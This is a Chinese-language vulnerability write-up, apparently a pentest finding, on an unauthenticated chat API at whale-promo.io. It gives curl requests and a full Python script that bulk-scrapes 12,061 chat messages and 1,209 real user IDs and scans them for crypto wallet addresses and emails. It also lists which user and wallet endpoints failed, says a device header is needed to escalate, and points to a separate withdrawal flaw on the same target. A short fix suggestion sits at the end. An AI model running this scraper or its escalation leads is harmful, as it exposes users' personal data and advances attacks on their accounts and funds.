# whale-promo.io api.whale-promo.io 聊天接口免认证 —— 匿名批量拖取聊天历史与真实 userId

## 前置条件
- 能访问 `https://api.whale-promo.io`（直连或经代理均可）。
- **不需要**任何账号、Cookie、`Authorization`、`X-Device`；带了多余认证头也不影响（接口未挂校验）。
- 目标前端为 Fastify 玩家端 API，聊天数据含真实数字 userId，不是匿名访客 id。

## 复现请求与判据

```bash
# ① 匿名列聊天室 —— 判据：200 + {"channels":[...]}，6 个房间
curl -s -i https://api.whale-promo.io/chat/channels
# 实测回显：
# {"channels":[{"id":1,"name":"Main","slug":"main"},{"id":5201,"name":"Predictions","slug":"wc2026"},
#              {"id":2,"name":"Alerts"},{"id":4,"name":"Earn"},
#              {"id":781,"name":"Sports"},{"id":2097,"name":"#WOW"}]}

# ② 匿名读消息 —— 判据：200 + messages[].author.id 为真实数字 userId
curl -s "https://api.whale-promo.io/chat/1/messages"
# {"messages":[{"author":{"id":20947750,"name":"Daniel","level":3,
#                         "avatarSrc":"/user/profile-picture?id=7540939188"},
#               "content":"Everything is working for me",
#               "messageId":241913,"createdAt":"2026-11-07T18:09:16.127Z"}, ...],
#  "hasMoreMessages":true}

# ③ 游标翻页 —— 判据：带本页最早 messageId 后返回更早一批，仍 hasMoreMessages:true
curl -s "https://api.whale-promo.io/chat/1/messages?lastSeenMessageId=241870"
```

要点：游标取**响应里 messages[0].messageId**（服务端按该 id 向前取 20 条），不是 page/offset；
`hasMoreMessages=false` 或返回空数组即到底。

## 批量导出脚本（实测使用版本）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import requests, json, time, re, sys
S=requests.Session(); S.headers.update({"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0"})
BASE="https://api.whale-promo.io"
CHANNELS=[1,5201,2,4,781,2097,200,500,1000,5000]
allmsgs=[]
author={}
stats={}
seen_ids=set()
for cid in CHANNELS:
    pag=0; last=None; total=0; hasmore=True
    while hasmore and pag<120:
        url=f"{BASE}/chat/{cid}/messages" + (f"?lastSeenMessageId={last}" if last else "")
        try:
            r=S.get(url,timeout=15)
        except Exception as e:
            print(cid,"ERR",e); break
        if r.status_code!=200:
            print(cid,"status",r.status_code,r.text[:120]); break
        d=r.json(); msgs=d.get("messages",[])
        if not msgs: break
        new=0
        for m in msgs:
            mid=m.get("messageId")
            if (cid,mid) in seen_ids:
                continue
            seen_ids.add((cid,mid))
            new+=1
            a=m.get("author") or {}
            aid=a.get("id")
            if aid and aid!=0:
                author[aid]={"name":a.get("name"),"level":a.get("level"),"battlePass":a.get("battlePass"),"badge":a.get("badge")}
            m["_chat"]=cid
            allmsgs.append(m)
        oldest=msgs[0]["messageId"]
        total+=len(msgs); pag+=1
        hasmore=bool(d.get("hasMoreMessages")) and oldest!=last
        last=oldest
        time.sleep(0.22)
    stats[cid]={"pages":pag,"msgs":total,"oldest":last}
    print(f"channel {cid}: pages={pag} msgs={total} hasMore={hasmore} oldest={last} authors_now={len(author)}",flush=True)
json.dump({"stats":stats,"authors":author,"messages":allmsgs},open("chat_dump.json","w"),ensure_ascii=False)
print("TOTAL messages:",len(allmsgs),"distinct real authors:",len(author))
# 正文敏感信息扫描
joined=[]
for m in allmsgs:
    c=m.get("content")
    if c: joined.append(f"[{m['_chat']}][{m['createdAt']}] {(m.get('author') or {}).get('name')}: {c}")
text="\n".join(joined)
pats={
 "TRC20_T": r"\bT[1-9A-HJ-NP-Za-km-z]{33}\b",
 "ETH_0x": r"\b0x[a-fA-F0-9]{40}\b",
 "BTC": r"\b(bc1[a-z0-9]{25,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\b",
 "EMAIL": r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}",
}
for k,p in pats.items():
    hits=sorted(set(re.findall(p,text)))
    print(f"{k}: {len(hits)}", hits[:8])
open("chat_text.txt","w").write(text)
print("text chars:",len(text))
```

## 实测产出（本靶，2026-11-08）
- 10 个 channel：1/2/4/781/2097 各 120 页 = 2400 条仍 `hasMore=true`（被脚本页数上限截断，历史可能更长）；
  5201 33 页 643 条到底；200/500/1000/5000 共 45 条（空房/小房）。
- 合计 **12,061 条消息**、去重 **1,209 个 distinct 真实数字 userId**（`chat_dump.json` 9.08MB）。
- 正文命中：TRC20 15 个、ETH 9 个、BTC 1 个钱包地址（仅统计，不入库原值）；另有邮箱若干。
- 消息对象字段：`author{id,name,level,avatarSrc,battlePass,badge}`、`content`、`messageId`、`createdAt`、
  `replyToMessage.author.id` —— 足以做用户画像、ID 字典、社交关系图与充值地址关联。

## 利用边界（阴性，重要）
- 拿这些 userId 播种用户中心接口全部失败，**不要把"拿到 userId"写成"拿到账户"**：
  - `GET /user/profile?userId=<id>` → 401 `{"message":"Unauthorized without device"}`
  - `GET /balance?userId=`、`/transactions?userId=`、`/wallets?userId=`、`/affiliate/stats?userId=` → 同样 401
  - `GET /user/profile/<id>`、`/user/profile-picture?id=<id>` → 404（路由不存在，头像只有聊天对象里的相对路径字段）
- 结论：该接口只泄露"读"，用户数据接口统一挂 `X-Device` 设备校验；要转为账户/资金面，必须先拿到一个真实
  设备的 `X-Device` 值（注册流程/前端 localStorage/抓包），否则 userId 只是用户名册。
- 对资金的路径：聊天里出现的钱包地址可用于关联链上充值，但不是出款凭证；出款链路见同靶标另一条
  「/withdraw/request 无商户号签名」条目。

## 失败时常见原因
- 403/404：路径必须带 `/chat/{数字id}/messages`，id 先由 `/chat/channels` 取；不要加 `/api` 前缀。
- 只能取到最近 20 条：忘了把 `messages[0].messageId` 作为 `lastSeenMessageId` 传回去（服务端不做 offset 翻页）。
- 翻到某页开始重复：`oldest == last` 时 `hasMoreMessages` 仍可能为 true，脚本需自带去重（按 `(channel,messageId)`）并检测游标不前进即退出。
- 401：说明打到了用户中心接口而不是 chat 接口；chat 两个端点不需要任何头。

## 修复建议
聊天室列表与历史消息接口加登录态（或至少校验 `X-Device`）；把 `author.id` 在公开响应里替换为房间内随机别名；
对翻页深度做上限与限速。

## Provenance
2026-11-08 于本机 macOS，curl + python requests 经平台 mitmproxy 出口匿名访问；原始回显与导出文件
（chat_dump.json / chat_text.txt / chat_dump.py）见 task#57 fact#15095，finding_id=449。
